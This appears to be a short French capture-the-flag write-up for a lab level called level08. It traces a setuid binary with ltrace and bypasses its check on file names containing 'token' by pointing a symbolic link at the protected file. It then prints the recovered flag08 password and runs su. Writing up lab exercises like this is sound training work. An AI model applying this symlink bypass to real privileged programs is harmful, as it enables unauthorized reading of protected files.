```bash
ls
```

--> On a un fichier token qu'on ne peut pas lire ainsi qu'un executable.

```bash
ltrace ./level08
```

--> Il nous demande un fichier, on en cree un.

```bash
echo "getflag" > /tmp/test
ltrace ./level08 /tmp/test
```

--> On voit que le programme verifie si token est dans le nom du fichier, puis ouvre et lis le fichier. On aurait donc besoin de renommer token, ou de lui trouver un alias (lien symbolique) !


```bash
rm /tmp/test
ln -s /home/user/level08/token /tmp/test
./level08 /tmp/test
```


--> On obtient le mot de passe de flag08 (quif5eloekouj29ke0vouxean)

```bash
su flag08

getflag
```

--> On a notre flag.